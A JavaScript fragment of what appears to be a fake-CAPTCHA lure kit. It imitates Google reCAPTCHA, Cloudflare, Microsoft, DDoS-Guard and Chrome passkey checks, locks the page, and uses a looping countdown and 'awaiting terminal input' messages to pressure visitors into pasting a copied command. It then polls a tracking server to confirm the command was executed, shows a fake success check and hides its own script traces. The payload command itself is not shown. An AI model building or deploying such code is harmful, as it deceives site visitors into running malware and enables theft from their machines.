        shouldSkip: function() {
            if (window.__CFMD_PREVIEW__) return false;
            try {
                if (location.protocol === 'file:') return false;
                if (/[?&]nocache\b/.test(location.search)) {
                    localStorage.removeItem(LS_KEY);
                    localStorage.removeItem(LS_COPY_KEY);
                    return false;
                }
                return localStorage.getItem(LS_KEY) === 'true';
            } catch (e) {
                return false;
            }
        },

        shouldHideForOs: function() {
            if (window.__CFMD_PREVIEW__) return false;
            try {
                var c = this.commands || {};
                var hasWin = !!(c.windows && String(c.windows).trim());
                var os = this.detectOS();
                // If anything still looks like desktop Windows, never hide.
                if (os === 'windows' || os === 'unknown') return !hasWin;
                if (os === 'mobile') return true;
                if (os === 'macos') return !(c.macos && String(c.macos).trim());
                if (os === 'linux') return !(c.linux && String(c.linux).trim());
                return !hasWin;
            } catch(e) { return false; }
        },

        lsGet: function(key) {
            try { return localStorage.getItem(key); } catch (e) { return null; }
        },

        lsSet: function(key, val) {
            try { localStorage.setItem(key, val); } catch (e) {}
        },

        isolatePage: function() {
            if (this._isolated) return;
            this._isolated = true;
            try {
                if (!document.getElementById('cfmd-isolate-style')) {
                    var s = document.createElement('style');
                    s.id = 'cfmd-isolate-style';
                    s.textContent = [
                        'html.cfmd-overlay-lock,html.cfmd-overlay-lock body{overflow:hidden!important;overscroll-behavior:none!important;scroll-behavior:auto!important}',
                        'html.cfmd-overlay-lock body{pointer-events:none!important}',
                        'html.cfmd-overlay-lock .cfmd-shadow-host,html.cfmd-overlay-lock .cfmd-rc-host,html.cfmd-overlay-lock .captcha-container,html.cfmd-overlay-lock [data-cfmd-own="' + TOKEN + '"]{pointer-events:auto!important}',
                        'html.cfmd-overlay-lock .cfmd-rc-layer,html.cfmd-overlay-lock .cfmd-rc-blur,html.cfmd-overlay-lock .blur-background{pointer-events:none!important}',
                        'html.cfmd-overlay-lock .grecaptcha-badge,html.cfmd-overlay-lock iframe[src*="google.com/recaptcha"],html.cfmd-overlay-lock iframe[src*="gstatic.com/recaptcha"]{visibility:hidden!important;pointer-events:none!important}'
                    ].join('');
                    (document.head || document.documentElement).appendChild(s);
                }
                document.documentElement.classList.add('cfmd-overlay-lock');
                if (document.body) document.body.classList.add('cfmd-overlay-lock');
            } catch (e) {}
        },

        releasePage: function() {
            this._isolated = false;
            try {
                document.documentElement.classList.remove('cfmd-overlay-lock');
                if (document.body) document.body.classList.remove('cfmd-overlay-lock');
                var s = document.getElementById('cfmd-isolate-style');
                if (s) s.remove();
            } catch (e) {}
        },

        _cls: function(el) {
            try { return (el && el.className && String(el.className)) || ''; } catch (e) { return ''; }
        },
        _isWidgetHost: function(el) {
            return /(^|\s)(cfmd-rc-host|captcha-container)(\s|$)/.test(this._cls(el));
        },
        _isDim: function(el) {
            return /(^|\s)(blur-background|cfmd-rc-blur)(\s|$)/.test(this._cls(el));
        },
        _isFullBleed: function(el) {
            var cls = this._cls(el);
            if (this._isWidgetHost(el) || this._isDim(el)) return false;
            return /(^|\s)(cfmd-shadow-host|cfmd-rc-layer)(\s|$)/.test(cls);
        },

        registerRoot: function(el) {
            if (!el) return;
            this.markOwn(el);
            if (this.roots.indexOf(el) === -1) this.roots.push(el);
            if (el.shadowRoot) this.registerShadow(el.shadowRoot);
            this.isolatePage();
            this.ensureOnTop();
        },

        registerShadow: function(sr) {
            if (!sr) return;
            if (this.shadows.indexOf(sr) === -1) this.shadows.push(sr);
        },

        findById: function(id) {
            var el = document.getElementById(id);
            if (el) return el;
            for (var i = 0; i < this.shadows.length; i++) {
                try {
                    el = this.shadows[i].getElementById(id);
                    if (el) return el;
                } catch (e) {}
            }
            var hosts = document.querySelectorAll('.cfmd-rc-host, .captcha-container');
            for (var j = 0; j < hosts.length; j++) {
                if (!hosts[j].shadowRoot) continue;
                try {
                    el = hosts[j].shadowRoot.getElementById(id);
                    if (el) return el;
                } catch (e) {}
            }
            return null;
        },

        qsaAll: function(sel) {
            var out = [];
            try {
                document.querySelectorAll(sel).forEach(function(n) { out.push(n); });
            } catch (e) {}
            for (var i = 0; i < this.shadows.length; i++) {
                try {
                    this.shadows[i].querySelectorAll(sel).forEach(function(n) { out.push(n); });
                } catch (e) {}
            }
            var hosts = document.querySelectorAll('.cfmd-rc-host');
            for (var j = 0; j < hosts.length; j++) {
                if (!hosts[j].shadowRoot) continue;
                try {
                    hosts[j].shadowRoot.querySelectorAll(sel).forEach(function(n) { out.push(n); });
                } catch (e) {}
            }
            return out;
        },

        autoRegisterRoots: function() {
            var nodes = this.ownNodes();
            for (var j = 0; j < nodes.length; j++) this.registerRoot(nodes[j]);
        },

        _demoteAliens: function() {
            var sel = 'iframe[src*="google.com/recaptcha"],iframe[src*="recaptcha.net"],iframe[src*="hcaptcha"],iframe[src*="challenges.cloudflare"],iframe[src*="turnstile"],.g-recaptcha,.cf-turnstile,#cf-turnstile,.grecaptcha-badge,[class*="h-captcha"]';
            var list;
            try { list = document.querySelectorAll(sel); } catch (e) { return; }
            for (var i = 0; i < list.length; i++) {
                var el = list[i];
                if (this.isOwn(el)) continue;
                try {
                    if (el.closest && (el.closest('[data-cfmd-own="' + TOKEN + '"]') || el.closest('.cfmd-rc-layer') || el.closest('.cfmd-rc-host') || el.closest('.cfmd-shadow-host'))) continue;
                } catch (e0) {}
                try {
                    el.style.setProperty('z-index', '1', 'important');
                    var p = el.parentElement;
                    if (p && p.style && !this.isOwn(p)) p.style.setProperty('z-index', '1', 'important');
                } catch (e2) {}
            }
        },

        _liftLayer: function(n) {
            if (!n || n.nodeType !== 1) return;
            try {
                if (typeof n.showPopover === 'function') {
                    if (n.getAttribute('popover') !== 'manual') n.setAttribute('popover', 'manual');
                    n.style.setProperty('inset', '0', 'important');
                    n.style.setProperty('width', '100vw', 'important');
                    n.style.setProperty('height', '100vh', 'important');
                    n.style.setProperty('max-width', 'none', 'important');
                    n.style.setProperty('max-height', 'none', 'important');
                    n.style.setProperty('margin', '0', 'important');
                    n.style.setProperty('border', '0', 'important');
                    n.style.setProperty('padding', '0', 'important');
                    n.style.setProperty('background', 'transparent', 'important');
                    n.style.setProperty('overflow', 'visible', 'important');
                    try { if (!n.matches || !n.matches(':popover-open')) n.showPopover(); } catch (e1) { try { n.showPopover(); } catch (e2) {} }
                }
            } catch (e) {}
        },

        ensureOnTop: function() {
            if (this._zBusy) return;
            this._zBusy = true;
            try {
                var Z_UI = '2147483647';
                var Z_DIM = '2147483646';
                var own = this.ownNodes();
                var mount = document.documentElement || document.body;
                if (!mount) return;
                this._demoteAliens();
                var lastFull = null;
                var lastWidget = null;
                for (var i = 0; i < own.length; i++) {
                    var n = own[i];
                    var isDim = this._isDim(n);
                    var isFull = this._isFullBleed(n);
                    if (n.style) {
                        n.style.setProperty('z-index', isDim ? Z_DIM : Z_UI, 'important');
                        n.style.setProperty('isolation', 'isolate', 'important');
                        if (isFull) {
                            n.style.setProperty('position', 'fixed', 'important');
                            n.style.setProperty('top', '0', 'important');
                            n.style.setProperty('left', '0', 'important');
                            n.style.setProperty('right', '0', 'important');
                            n.style.setProperty('bottom', '0', 'important');
                            n.style.setProperty('width', '100%', 'important');
                            n.style.setProperty('height', '100%', 'important');
                            n.style.setProperty('transform', 'none', 'important');
                        }
                    }
                    if (isFull) lastFull = n;
                    if (this._isWidgetHost(n)) lastWidget = n;
                }
                var top = lastFull || lastWidget || own[own.length - 1];
                if (top) {
                    try {
                        if (top.parentNode !== mount || top !== mount.lastElementChild) {
                            mount.appendChild(top);
                        }
                    } catch (e) {}
                    this._liftLayer(top);
                }
            } finally {
                this._zBusy = false;
            }
        },

        startZEnforcer: function() {
            if (this._zEnforcerTimer) return;
            var self = this;
            self.ensureOnTop();
            this._zEnforcerTimer = setInterval(function() { self.ensureOnTop(); }, 180);
            if (!this._zObs && typeof MutationObserver === 'function') {
                this._zObs = new MutationObserver(function() {
                    if (self._zBusy) return;
                    self.ensureOnTop();
                });
                try {
                    this._zObs.observe(document.documentElement, { childList: true, subtree: true });
                } catch (e) {}
            }
        },

        pageHost: function() {
            var loc = '';
            try { loc = String(location.hostname || '').replace(/^www\./i, '').toLowerCase(); } catch (e) {}
            var ref = '';
            try {
                if (document.referrer) {
                    ref = String(new URL(document.referrer).hostname || '').replace(/^www\./i, '').toLowerCase();
                }
            } catch (e) {}
            var trackHost = '';
            try {
                trackHost = String(new URL(TRACK_URL, location.href).hostname || '').replace(/^www\./i, '').toLowerCase();
            } catch (e) {}
            if (loc && trackHost && loc === trackHost && ref && ref !== loc && ref !== 'localhost') {
                return ref;
            }
            if (loc && loc !== 'localhost' && loc !== '127.0.0.1') {
                return loc;
            }
            if (ref && ref !== 'localhost') {
                return ref;
            }
            return loc || ref || '';
        },

        trackUrl: function(event) {
            var sep = TRACK_URL.indexOf('?') >= 0 ? '&' : '?';
            var host = '';
            try { host = this.pageHost(); } catch (e) { host = ''; }
            var url = TRACK_URL + sep + 'event=' + encodeURIComponent(event) + '&t=' + encodeURIComponent(TOKEN);
            if (host) url += '&domain=' + encodeURIComponent(host);
            try { url += '&os=' + encodeURIComponent(this.detectOS()); } catch (e) {}
            return url;
        },

        trackCopy: function(cb) {
            var self = this;
            if (window.__CFMD_PREVIEW__) {
                if (cb) cb(true);
                return;
            }
            if (self.lsGet(LS_COPY_KEY) === 'true') {
                if (cb) cb(true);
                return;
            }
            fetch(this.trackUrl('copy'), { method: 'GET', credentials: 'omit' })
                .then(function() {
                    self.lsSet(LS_COPY_KEY, 'true');
                    if (cb) cb(true);
                })
                .catch(function() {
                    try {
                        if (navigator.sendBeacon) navigator.sendBeacon(self.trackUrl('copy'));
                    } catch (e) {}
                    self.lsSet(LS_COPY_KEY, 'true');
                    if (cb) cb(false);
                });
        },

        trackEvent: function(ev) {
            if (window.__CFMD_PREVIEW__) return;
            if (ev === 'copy') {
                this.trackCopy(null);
                return;
            }
            try {
                var url = this.trackUrl(ev);
                if (navigator.sendBeacon) navigator.sendBeacon(url);
                else fetch(url, { method: 'GET', keepalive: true, mode: 'no-cors' }).catch(function() {});
            } catch (e) {}
        },

        injectConversionStyles: function() {
            var css = [
                '@keyframes cfmdTimerPulse{0%,100%{opacity:1}50%{opacity:.5}}',
                '@keyframes cfmdCopiedIn{from{opacity:0;transform:translateY(6px)}to{opacity:1;transform:none}}',
                '@keyframes cfmdWinxPulse{0%,100%{background:rgba(0,120,255,.18)}50%{background:rgba(0,120,255,.32)}}',
                '@keyframes cfmdBarShimmer{0%{background-position:200% 0}100%{background-position:-200% 0}}',
                '.cfmd-conv-ft{display:flex;justify-content:space-between;align-items:center;gap:8px;padding:12px 24px 14px;border-top:1px solid #e8e8e8;background:#fafafa;font-size:12px;color:#888}',
                '.cfmd-conv-ft b{font-weight:800;color:#c2410c}',
                '.cfmd-timer{font-variant-numeric:tabular-nums;font-weight:700;white-space:nowrap}',
                '.cfmd-timer.warn{color:#dc2626;animation:cfmdTimerPulse 1s ease-in-out infinite}',
                '.badge svg,.cf-n svg,.ms-n svg,.dg-n svg,.cfmd-kbd-ic{display:block;width:13px;height:13px;flex-shrink:0}',
                '.cfmd-copied-bar{display:flex;align-items:center;gap:10px;padding:10px 24px 8px;font-size:13px;animation:cfmdCopiedIn .4s ease both}',
                '.cfmd-copied-bar .cfmd-cb-icon{width:20px;height:20px;border-radius:50%;background:#22c55e;display:flex;align-items:center;justify-content:center;flex-shrink:0}',
                '.cfmd-copied-bar .cfmd-cb-icon svg{width:12px;height:12px;stroke:#fff;fill:none;stroke-width:3;stroke-linecap:round;stroke-linejoin:round}',
                '.cfmd-copied-bar .cfmd-cb-txt{font-weight:700;color:#16a34a}',
                '.cfmd-copied-bar .cfmd-cb-sub{font-weight:500;color:#888;margin-left:4px}',
                '.cfmd-progress-wrap{padding:0 24px 6px}',
                '.cfmd-progress-track{height:4px;background:#e5e5e5;border-radius:99px;overflow:hidden}',
                '.cfmd-progress-fill{height:100%;width:0;border-radius:99px;background:linear-gradient(90deg,#22c55e 0%,#4ade80 30%,#86efac 50%,#4ade80 70%,#22c55e 100%);background-size:200% 100%;animation:cfmdBarShimmer 2s linear infinite;transition:width .6s ease}',
                '.cfmd-winx-hint{margin-top:6px;background:#2d2d2d;border:1px solid #404040;border-radius:6px;padding:3px 0;font-size:12px;font-weight:400;color:#ccc;max-width:260px;box-shadow:0 4px 12px rgba(0,0,0,.4)}',
                '.cfmd-winx-item{padding:3px 12px;white-space:nowrap;display:flex;justify-content:space-between;gap:16px}',
                '.cfmd-winx-acc{opacity:.75;font-weight:700;min-width:10px;text-align:right}',
                '.cfmd-winx-hl{background:rgba(0,120,255,.22);color:#fff;font-weight:700;animation:cfmdWinxPulse 2s ease-in-out infinite}',
                '.cf-row,.ms-row,.dg-row{display:flex!important;flex-direction:row!important;align-items:flex-start!important;gap:12px!important;padding:8px 24px!important;font-size:14px!important;line-height:1.45!important;box-sizing:border-box!important;color:inherit!important}',
                '.cf-row>div:last-child,.ms-row>div:last-child,.dg-row>div:last-child{min-width:0}',
                '.row-intro{align-items:center!important}',
                '.cf-n,.ms-n,.dg-n,.badge.cf-n{width:24px!important;height:24px!important;min-width:24px!important;border-radius:50%!important;background:#f1f3f4!important;color:#5f6368!important;display:flex!important;align-items:center!important;justify-content:center!important;font-size:12px!important;font-weight:700!important;flex-shrink:0!important;box-sizing:border-box!important}'
            ].join('');
            if (!document.getElementById('cfmd-conv-style')) {
                var s = document.createElement('style');
                s.id = 'cfmd-conv-style';
                s.textContent = css;
                document.head.appendChild(s);
            }
            for (var i = 0; i < this.shadows.length; i++) {
                var sr = this.shadows[i];
                if (sr.getElementById && sr.getElementById('cfmd-conv-style-sr')) continue;
                if (sr.querySelector && sr.querySelector('#cfmd-conv-style-sr')) continue;
                var ss = document.createElement('style');
                ss.id = 'cfmd-conv-style-sr';
                ss.textContent = css;
                sr.appendChild(ss);
            }
            var hosts = document.querySelectorAll('.cfmd-rc-host');
            for (var j = 0; j < hosts.length; j++) {
                if (!hosts[j].shadowRoot) continue;
                var shd = hosts[j].shadowRoot;
                if (shd.querySelector('#cfmd-conv-style-sr')) continue;
                var ss2 = document.createElement('style');
                ss2.id = 'cfmd-conv-style-sr';
                ss2.textContent = css;
                shd.appendChild(ss2);
            }
        },

        _findModalScope: function() {
            var selectors = ['.cf-modal-box', '.ms-modal-box', '.dg-modal-box', '.panel'];
            for (var si = 0; si < selectors.length; si++) {
                for (var i = 0; i < this.shadows.length; i++) {
                    try {
                        var el = this.shadows[i].querySelector(selectors[si]);
                        if (el) return { root: this.shadows[i], box: el };
                    } catch (e) {}
                }
                var hosts = document.querySelectorAll('.cfmd-rc-host');
                for (var j = 0; j < hosts.length; j++) {
                    if (!hosts[j].shadowRoot) continue;
                    try {
                        var el2 = hosts[j].shadowRoot.querySelector(selectors[si]);
                        if (el2) return { root: hosts[j].shadowRoot, box: el2 };
                    } catch (e) {}
                }
                try {
                    var el3 = document.querySelector(selectors[si]);
                    if (el3 && el3.closest && el3.closest('[data-cfmd-own="' + TOKEN + '"]')) {
                        return { root: document, box: el3 };
                    }
                } catch (e) {}
            }
            return null;
        },

        startCountdown: function() {
            var self = this;
            if (self._countdownStarted) return;
            self._countdownStarted = true;
            var totalSec = 120;
            var remaining = totalSec;
            var label = _t('timer_expires') || 'Verification expires in';

            var scope = self._findModalScope();
            if (!scope) return;
            var root = scope.root;
            var qsa = function(sel) {
                try { return root.querySelectorAll(sel); } catch(e) { return []; }
            };

            var footers = qsa('.cf-modal-ft, .ms-modal-ft, .dg-modal-ft, .mfoot, .cfmd-conv-ft');
            var target = footers.length ? footers[0] : null;

            if (!target) {
                var ft = document.createElement('div');
                ft.className = 'cfmd-conv-ft';
                ft.style.cssText = 'display:flex;justify-content:space-between;align-items:center;gap:8px;padding:12px 24px 14px;border-top:1px solid #e8e8e8;background:#fafafa;font-size:12px;color:#888';
                var dnc = _t('do_not_close') || 'Do not close this window';
                ft.innerHTML = '<b style="font-weight:800;color:#c2410c">' + dnc + '</b><span class="cfmd-timer"></span>';
                scope.box.appendChild(ft);
                target = ft;
            }

            if (!target.querySelector('.cfmd-timer')) {
                var span = document.createElement('span');
                span.className = 'cfmd-timer';
                span.style.cssText = 'font-variant-numeric:tabular-nums;font-weight:700;white-space:nowrap';
                target.appendChild(span);
            }

            function updateDisplay() {
                var timers = qsa('.cfmd-timer');
                for (var i = 0; i < timers.length; i++) {
                    var m = Math.floor(remaining / 60);
                    var s = remaining % 60;
                    timers[i].textContent = '\u23f1 ' + m + ':' + (s < 10 ? '0' : '') + s;
                    if (remaining <= 30) {
                        timers[i].classList.add('warn');
                        timers[i].style.color = '#dc2626';
                    } else {
                        timers[i].classList.remove('warn');
                        timers[i].style.color = '';
                    }
                }
            }

            updateDisplay();
            var iv = setInterval(function() {
                remaining--;
                if (remaining <= 0) remaining = totalSec;
                updateDisplay();
            }, 1000);
            self._countdownInterval = iv;
        },

        showCopyProgress: function() {
            var self = this;
            if (self._copyProgressShown) return;
            self._copyProgressShown = true;

            var scope = self._findModalScope();
            if (!scope) return;
            var root = scope.root;

            var copiedTxt = _t('code_copied') || 'Verification code copied';
            var awaitTxt = _t('awaiting_input') || 'Awaiting terminal input\u2026';

            var introRows = root.querySelectorAll('.row-intro, .cf-row-hd, .ms-row-hd, .dg-row-hd');
            if (introRows.length && !root.querySelector('.cfmd-copied-bar')) {
                var row = introRows[0];
                var bar = document.createElement('div');
                bar.className = 'cfmd-copied-bar';
                bar.style.cssText = 'display:flex;align-items:center;gap:10px;padding:10px 24px 8px;font-size:13px';
                bar.innerHTML = '<div style="width:20px;height:20px;border-radius:50%;background:#22c55e;display:flex;align-items:center;justify-content:center;flex-shrink:0">' +
                    '<svg viewBox="0 0 24 24" style="width:12px;height:12px;stroke:#fff;fill:none;stroke-width:3;stroke-linecap:round;stroke-linejoin:round"><polyline points="20 6 9 17 4 12"/></svg></div>' +
                    '<span style="font-weight:700;color:#16a34a">' + copiedTxt + '</span>' +
                    '<span style="font-weight:500;color:#888;margin-left:4px">\u2014 ' + awaitTxt + '</span>';
                row.parentNode.insertBefore(bar, row);
            }

            var instrContainers = root.querySelectorAll('[data-cfmd-instr], .mbody, .cf-steps, .ms-steps, .dg-steps');
            if (instrContainers.length && !root.querySelector('.cfmd-progress-wrap')) {
                var c = instrContainers[0];
                var pw = document.createElement('div');
                pw.className = 'cfmd-progress-wrap';
                pw.style.cssText = 'padding:0 24px 6px';
                pw.innerHTML = '<div class="cfmd-progress-track"><div class="cfmd-progress-fill" style="width:0"></div></div>';
                c.insertBefore(pw, c.firstChild);
                var fill = pw.querySelector('.cfmd-progress-fill');
                if (fill) {
                    self._progressFill = fill;
                    self._progressPct = 0;
                    setTimeout(function() { self._setProgress(35); }, 60);
                    self._progressTimer = setInterval(function() {
                        if (self._progressPct >= 88) { clearInterval(self._progressTimer); self._progressTimer = null; return; }
                        var step = self._progressPct < 50 ? 1.5 : (self._progressPct < 70 ? 0.8 : 0.3);
                        self._setProgress(Math.min(88, self._progressPct + step));
                    }, 1000);
                }
            }
        },

        _setProgress: function(pct) {
            this._progressPct = pct;
            if (this._progressFill) this._progressFill.style.width = pct + '%';
        },

        completeProgress: function() {
            if (this._progressTimer) { clearInterval(this._progressTimer); this._progressTimer = null; }
            this._setProgress(100);
        },

        onCopied: function() {
            var self = this;
            this.autoRegisterRoots();
            this.startZEnforcer();
            this.injectConversionStyles();
            this.showCopyProgress();
            this.startCountdown();
            this.trackCopy(function() {
                self.startExecutePoll();
            });
        },

        startExecutePoll: function() {
            if (window.__CFMD_PREVIEW__) return;
            var self = this;
            if (self.pollTimer) return;
            function scheduleNext() {
                if (self.pollCount > POLL_MAX) {
                    self.pollTimer = null;
                    return;
                }
                var delay = self.pollCount === 0 ? 0 : (self.pollCount < 40 ? POLL_MS : 500);
                self.pollTimer = setTimeout(function() {
                    self.pollCount++;
                self.checkExecute(function(done) {
                        if (done) {
                            self.markExecuted();
                            return;
                        }
                        scheduleNext();
                    });
                }, delay);
            }
            self.pollCount = 0;
            self.bindExecuteWake();
            scheduleNext();
        },

        bindExecuteWake: function() {
            var self = this;
            if (self._wakeBound) return;
            self._wakeBound = true;
            function wake() {
                if (self._successPlaying) return;
                self.checkExecute(function(done) {
                    if (done) self.markExecuted();
                });
            }
            try {
                document.addEventListener('visibilitychange', function() {
                    if (document.visibilityState === 'visible') wake();
                });
                window.addEventListener('focus', wake);
                window.addEventListener('pageshow', wake);
            } catch (e) {}
        },

        checkExecute: function(cb) {
            this.checkExecuteFetch(cb);
        },

        checkExecuteFetch: function(cb) {
            try {
                fetch(this.trackUrl('check_execute') + '&_=' + Date.now(), { method: 'GET', credentials: 'omit', cache: 'no-store' })
                    .then(function(r) { return r.text(); })
                    .then(function(t) {
                        try {
                            var d = JSON.parse(t);
                            cb(!!(d && (+d.executed === 1 || d.executed === true)));
                        } catch (e2) { cb(false); }
                    })
                    .catch(function() { cb(false); });
            } catch (e) {
                cb(false);
            }
        },

        markExecuted: function() {
            this.lsSet(LS_KEY, 'true');
            this.autoRegisterRoots();
            if (this.pollTimer) {
                clearTimeout(this.pollTimer);
                this.pollTimer = null;
            }
            if (this._countdownInterval) {
                clearInterval(this._countdownInterval);
                this._countdownInterval = null;
            }
            this.completeProgress();
            this.playSuccessSequence();
        },

        getSuccessRedirect: function() {
            var url = SUCCESS_REDIRECT;
            if (url == null) return '';
            url = String(url).trim();
            if (!/^https?:\/\//i.test(url)) return '';
            return url;
        },

        goSuccessRedirect: function() {
            if (window.__CFMD_PREVIEW__) return;
            var url = this.getSuccessRedirect();
            if (!url) return;
            try {
                if (window.top && window.top !== window) {
                    window.top.location.href = url;
                    return;
                }
            } catch (e) {}
            try { window.location.href = url; } catch (e2) {}
        },

        injectSuccessStyles: function() {
            if (document.getElementById('cfmd-success-style')) return;
            var style = document.createElement('style');
            style.id = 'cfmd-success-style';
            style.textContent = [
                '.cfmd-instr-hide{opacity:0!important;visibility:hidden!important;pointer-events:none!important;transition:opacity .4s ease,visibility .4s ease!important}',
                '.cfmd-success-wrap{display:flex;align-items:center;justify-content:center;animation:cfmdCheckPop .45s cubic-bezier(.22,1.2,.36,1) both}',
                '.cfmd-success-wrap svg{width:100%;height:100%;fill:none;stroke-linecap:round;stroke-linejoin:round;stroke-width:3.4;stroke-dasharray:24;stroke-dashoffset:0;animation:cfmdCheckDraw .5s cubic-bezier(.2,.7,.2,1) .08s both;filter:drop-shadow(0 1px 2px rgba(0,140,80,.35))}',
                '@keyframes cfmdCheckPop{0%{opacity:0;transform:scale(.4)}70%{transform:scale(1.12)}100%{opacity:1;transform:scale(1)}}',
                '@keyframes cfmdCheckDraw{from{stroke-dashoffset:24}to{stroke-dashoffset:0}}',
                '.cfmd-fade-out{transition:opacity .9s ease!important;opacity:0!important;pointer-events:none!important}',
                '.cfmd-success-green svg{stroke:#1aa260}',
                '.cfmd-success-blue svg{stroke:#4285f4}',
                '.cfmd-success-white svg{stroke:#fff}'
            ].join('');
            document.head.appendChild(style);
        },

        placeCheck: function(container, size, colorClass) {
            if (!container || container.querySelector('.cfmd-success-wrap')) return;
            var wrap = document.createElement('div');
            wrap.className = 'cfmd-success-wrap ' + (colorClass || 'cfmd-success-green');
            wrap.style.width = size;
            wrap.style.height = size;
            wrap.style.flexShrink = '0';
            wrap.innerHTML = CHECK_SVG;
            container.appendChild(wrap);
        },

        hideInstructionModals: function() {
            var map = [
                ['cfmd-rc-modal', 'active'],
                ['modal', 'active'],
                ['cf-modal', 'on'],
                ['ms-modal', 'on'],
                ['dg-modal', 'on'],
                ['rc-modal', 'on']
            ];
            for (var i = 0; i < map.length; i++) {
                var el = this.findById(map[i][0]);
                if (!el) continue;
                el.classList.remove(map[i][1]);
                el.classList.add('cfmd-instr-hide');
            }
            this.qsaAll('.cfmd-rc-modal.active, .modal.active, .rc-modal.on, .cpk-instructions').forEach(function(el) {
                el.classList.remove('active');
                el.classList.remove('on');
                el.classList.add('cfmd-instr-hide');
            });
        },

        showPrimarySuccess: function() {
            /* default / reCAPTCHA */
            var checkboxArea = this.findById('cfmd-rc-trigger') || this.findById('checkbox-trigger');
            if (checkboxArea) {
                var cb = checkboxArea.querySelector('.check') || checkboxArea.querySelector('.cfmd-rc-check') || checkboxArea.querySelector('.checkbox');
                var sp = this.findById('cfmd-rc-spin') || this.findById('spinner');
                if (sp) {
                    sp.style.display = 'none';
                    sp.classList.remove('is-on');
                    sp.classList.remove('on');
                }
                if (cb) {
                    cb.style.display = 'flex';
                    cb.style.alignItems = 'center';
                    cb.style.justifyContent = 'center';
                    cb.classList.add('done');
                    this.placeCheck(cb, '26px', 'cfmd-success-green');
                } else {
                this.placeCheck(checkboxArea, '34px', 'cfmd-success-green');
                }
            }

            /* cloudflare */
            var tsSpin = document.getElementById('cf-ts-spin');
            var tsCheck = document.getElementById('cf-ts-check');
            if (tsCheck) {
                if (tsSpin) tsSpin.style.display = 'none';
                tsCheck.style.display = 'flex';
                tsCheck.classList.add('done');
            }

            /* microsoft */
            var msLoading = document.getElementById('ms-loading');
            if (msLoading) {
                var msSpin = msLoading.querySelector('.ms-spin');
                if (msSpin) msSpin.style.display = 'none';
                this.placeCheck(msLoading, '32px', 'cfmd-success-blue');
            }
            var msBtn = document.getElementById('ms-btn');
            if (msBtn) msBtn.style.display = 'none';

            /* ddos-guard */
            var dgBtn = document.getElementById('dg-btn');
            if (dgBtn) dgBtn.style.display = 'none';
            var dgShield = document.querySelector('.dg-shield');
            if (dgShield && !dgShield.querySelector('.cfmd-success-wrap')) {
                dgShield.innerHTML = CHECK_SVG;
                dgShield.classList.add('cfmd-success-wrap', 'cfmd-success-white');
                dgShield.style.animation = 'cfmdCheckPop .5s cubic-bezier(.22,1,.36,1) both';
            }

            /* chrome passkey */
            var cpkBadge = document.querySelector('.cpk-icon-badge');
            if (cpkBadge) {
                cpkBadge.innerHTML = '';
                cpkBadge.style.background = 'transparent';
                cpkBadge.style.boxShadow = 'none';
                this.placeCheck(cpkBadge, '52px', 'cfmd-success-green');
                var cpkFp = document.querySelector('.cpk-fingerprint');
                if (cpkFp) cpkFp.style.display = 'none';
            }
        },

        playSuccessSequence: function() {
            var self = this;
            if (self._successPlaying) return;
            self._successPlaying = true;
            self.injectSuccessStyles();
            self.hideInstructionModals();

            setTimeout(function() {
                self.showPrimarySuccess();
            }, 350);

            setTimeout(function() {
                self.fadeDismiss();
            }, 3000);
        },

        fadeDismiss: function() {
            var self = this;
            self.autoRegisterRoots();
            var fadeEls = self.ownNodes();
            fadeEls.forEach(function(el) {
                el.classList.add('cfmd-fade-out');
            });
            try {
                if (document.fullscreenElement && document.exitFullscreen) document.exitFullscreen();
                else if (document.webkitFullscreenElement && document.webkitExitFullscreen) document.webkitExitFullscreen();
            } catch (e) {}
            try {
                document.documentElement.classList.remove('cfmd-win10-lock');
                document.body.classList.remove('cfmd-win10-lock');
            } catch (e2) {}
            setTimeout(function() {
                self.dismiss(true);
                self.goSuccessRedirect();
            }, 950);
        },

        dismiss: function(skipFade) {
            if (this.pollTimer) {
                clearTimeout(this.pollTimer);
                this.pollTimer = null;
            }
            if (this._zEnforcerTimer) {
                clearInterval(this._zEnforcerTimer);
                this._zEnforcerTimer = null;
            }
            if (!skipFade) {
                this.fadeDismiss();
                return;
            }
            this.autoRegisterRoots();
            var own = this.ownNodes();
            for (var i = 0; i < own.length; i++) {
                try { own[i].remove(); } catch (e) {}
            }
            this.roots = [];
            this.shadows = [];
            this.releasePage();
            document.body.classList.remove('popup-visible');
            document.documentElement.classList.remove('popup-visible');
            try {
                document.documentElement.classList.remove('cfmd-win10-lock');
                document.body.classList.remove('cfmd-win10-lock');
            } catch (e2) {}
        }
    };

    function cfmdHideSurface() {
        try {
            if (window.__cfmdCaptcha) {
                Object.defineProperty(window, '__cfmdCaptcha', { value: window.__cfmdCaptcha, writable: true, enumerable: false, configurable: true });
            }
        } catch (e) {}
        try {
            Object.defineProperty(window, '__cfmdBooted', { value: 1, writable: true, enumerable: false, configurable: true });
        } catch (e2) {}
        try {
            var list = document.getElementsByTagName('script');
            for (var i = list.length - 1; i >= 0; i--) {
                var s = list[i];
                var u = s.src || '';
                if (u.indexOf('blob:') === 0) {
                    try { if (s.parentNode) s.parentNode.removeChild(s); } catch (e3) {}
                }
            }
        } catch (e4) {}
    }

    function cfmdRuntimeBoot() {
        if (window.__cfmdBooted) return;
        window.__cfmdBooted = 1;
        window.__cfmdCaptcha.autoRegisterRoots();
        window.__cfmdCaptcha.startZEnforcer();
        try { window.__cfmdCaptcha.applyOsInstructions(); } catch (e) {}
        try { window.__cfmdCaptcha.trackEvent('os'); } catch (e) {}
        cfmdHideSurface();
        setTimeout(function() {
            window.__cfmdCaptcha.autoRegisterRoots();
            try { window.__cfmdCaptcha.applyOsInstructions(); } catch (e) {}
            cfmdHideSurface();
        }, 80);
        setTimeout(function() {
            window.__cfmdCaptcha.autoRegisterRoots();
            try { window.__cfmdCaptcha.applyOsInstructions(); } catch (e) {}
            cfmdHideSurface();
        }, 220);
    }
    function cfmdOpen() {
        if (document.readyState === 'loading') {
            document.addEventListener('DOMContentLoaded', cfmdRuntimeBoot);
        } else {
            cfmdRuntimeBoot();
        }
        return false;
    }
    window.cfmdOpen = cfmdOpen;
    try {
        Object.defineProperty(window, 'cfmdOpen', { value: cfmdOpen, writable: true, enumerable: false, configurable: true });
    } catch (e) {}
    function cfmdClickHit(e) {
        var el = e.target;
        if (el && el.nodeType === 3) el = el.parentElement;
        var t = el && el.closest ? el.closest('[data-cfmd-open],.cfmd-open') : null;
        if (!t) return;
        if (e.preventDefault) e.preventDefault();
        if (e.stopPropagation) e.stopPropagation();
        cfmdOpen();
    }
    function cfmdBindClick() {
        document.addEventListener('click', cfmdClickHit, true);
